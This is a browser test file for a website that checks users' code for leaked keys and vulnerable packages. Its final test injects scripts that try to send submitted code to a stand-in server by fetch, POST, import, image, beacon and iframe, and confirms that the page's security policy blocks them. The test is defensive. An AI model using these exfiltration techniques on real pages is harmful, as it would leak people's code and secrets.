// Opens the page check/ in a real Chrome. The important test here is the last one: people
// trust this page with their code, so nothing may get out. Run it from the main folder:
//   go run ./website && node --test website/browser.test.js
import assert from "node:assert/strict";
import { spawn } from "node:child_process";
import { existsSync, mkdtempSync, readFileSync, rmSync } from "node:fs";
import { createServer } from "node:http";
import { tmpdir } from "node:os";
import { extname, join } from "node:path";
import { test } from "node:test";
import { fileURLToPath } from "node:url";

const chrome = [process.env.CHROME, "/usr/bin/google-chrome", "/usr/bin/chromium", "/Applications/Google Chrome.app/Contents/MacOS/Google Chrome",
  "C:/Program Files/Google/Chrome/Application/chrome.exe"].find((file) => file && existsSync(file));
const skip = !chrome && !process.env.CI ? "Chrome isn't installed here" : false; // in CI, it must run

const files = fileURLToPath(new URL("public", import.meta.url));
const TYPES = { ".html": "text/html", ".js": "text/javascript", ".css": "text/css", ".json": "application/json", ".svg": "image/svg+xml" };

const listen = async (answer) => {
  const server = createServer(answer);
  await new Promise((resolve) => server.listen(0, "127.0.0.1", resolve));
  return { server, address: `http://127.0.0.1:${server.address().port}` };
};

// visit opens a page in Chrome until the page sends something to /told, and returns that.
// change can edit a file before the browser gets it.
async function visit(path, change) {
  let tell;
  const told = new Promise((resolve) => { tell = resolve; });
  const { server, address } = await listen((request, response) => {
    const name = new URL(request.url, "http://x").pathname;
    if (name === "/told") {
      let body = "";
      request.on("data", (part) => { body += part; }).on("end", () => { response.end(); tell(JSON.parse(body)); });
      return;
    }
    const file = join(files, name.endsWith("/") ? `${name}index.html` : name);
    if (!existsSync(file)) return response.writeHead(404).end();
    const data = readFileSync(file);
    response.setHeader("Content-Type", TYPES[extname(file)] ?? "application/octet-stream");
    response.end(change(name, TYPES[extname(file)] ? data.toString() : data));
  });
  const profile = mkdtempSync(join(tmpdir(), "oopsdex-chrome-"));
  const browser = spawn(chrome, ["--headless", "--no-sandbox", "--disable-gpu", "--no-first-run", "--no-proxy-server", `--user-data-dir=${profile}`,
    "--host-resolver-rules=MAP * ~NOTFOUND, EXCLUDE 127.0.0.1", address + path], { stdio: "ignore" });
  const closed = new Promise((resolve) => { browser.on("close", resolve); });
  let timer;
  try {
    return await Promise.race([told, new Promise((_, reject) => { timer = setTimeout(() => reject(new Error("the page said nothing for 40 seconds")), 40_000); })]);
  } finally {
    clearTimeout(timer);
    browser.kill();
    await closed;
    server.closeAllConnections();
    server.close();
    try {
      rmSync(profile, { recursive: true, force: true, maxRetries: 5 });
    } catch {} // a part of Chrome can still be closing. The system empties this folder later.
  }
}

test("the page checks the example", { skip }, async () => {
  const page = await visit("/check/?example", (name, data) => (name !== "/check/report.js" ? data : `${data}
    const look = setInterval(() => {
      if (!document.querySelector("#top.done")) return;
      clearInterval(look);
      for (const all of document.querySelectorAll("#report details")) all.open = true;
      const page = { say: say.textContent, report: report.innerText, html: document.documentElement.outerHTML };
      document.querySelector(".question button").click();
      setInterval(() => {
        if (!/Asking/.test(report.innerText)) fetch("/told", { method: "POST", body: JSON.stringify({ ...page, answer: report.innerText }) });
      }, 50);
    }, 50);`));
  assert.equal(page.say, "Found 4 possible problems in the example.");
  for (const want of ["An AWS access key is in the code", "resources/js/upload.js:3", "A secret Stripe key is in the code",
    "Laravel's debug mode is switched on in the code", "Ask OSV.dev and Packagist", "lodash 4.17.15"]) {
    assert.ok(page.report.includes(want), `the report has no "${want}":\n${page.report}`);
  }
  assert.ok(!/Asking|can't reach/i.test(page.report), "the page asked about the packages without a click");
  assert.match(page.answer, /Can't reach .*so the packages weren't checked/); // this Chrome has no internet
  for (const secret of ["0123456789ABCDEF", "0123456789abcd"]) assert.ok(!page.html.includes(secret), "a key is on the page");
});

test("a page that can't load its scripts says it", { skip }, async () => {
  const { say } = await visit("/check/?example", (name, data) => {
    if (name === "/check/run.js") return "this is not JavaScript";
    if (name !== "/check/report.js") return data;
    return `${data}\nsetInterval(() => { if (/stopped/.test(say.textContent)) fetch("/told", { method: "POST", body: JSON.stringify({ say: say.textContent }) }); }, 50);`;
  });
  assert.equal(say, "The check stopped. Load this page again, or try another browser.");
});

// Each of these tries to reach another website. The names say from where.
const escape = (from, other) => `
  const tries = {
    fetch: () => fetch("${other}/${from}-fetch", { mode: "no-cors" }),
    post: () => fetch("${other}/${from}-post", { method: "POST", mode: "no-cors", body: "code" }),
    import: () => import("${other}/${from}-import.js"),
    ${from === "page" ? `
    image: () => new Promise((done) => { const i = new Image(); i.onload = i.onerror = done; i.src = "${other}/page-image"; }),
    beacon: () => navigator.sendBeacon("${other}/page-beacon", "code"),
    frame: () => { const f = document.createElement("iframe"); f.src = "${other}/page-frame"; document.body.append(f); },` : ""}
  };
  await Promise.all(Object.values(tries).map(async (go) => { try { await go(); } catch {} }));
  await new Promise((done) => setTimeout(done, 300));`;

test("nothing can be sent to another website", { skip }, async () => {
  let got = [];
  const other = await listen((request, response) => {
    got.push(request.url.slice(1));
    response.setHeader("Access-Control-Allow-Origin", "*");
    response.setHeader("Content-Type", "text/javascript");
    response.end();
  });
  const attack = (policy) => visit("/check/", (name, data) => {
    if (name === "/check/worker.js") return `(async () => { ${escape("worker", other.address)} postMessage({ ready: true }); })();`;
    if (name === "/check/report.js") return `${data}\n (async () => { await ready; ${escape("page", other.address)} fetch("/told", { method: "POST", body: "{}" }); })();`;
    if (name === "/check/") return policy ? data : data.replace(/<meta http-equiv="Content-Security-Policy"[^>]*>/, "");
    return data;
  });
  try {
    await attack(true);
    assert.deepEqual(got, []);

    // Without the policy, all of them get out. Otherwise this test would prove nothing.
    await attack(false);
    assert.deepEqual([...new Set(got)].sort(), ["page-beacon", "page-fetch", "page-frame", "page-image", "page-import.js", "page-post",
      "worker-fetch", "worker-import.js", "worker-post"]);
  } finally {
    other.server.close();
  }
});
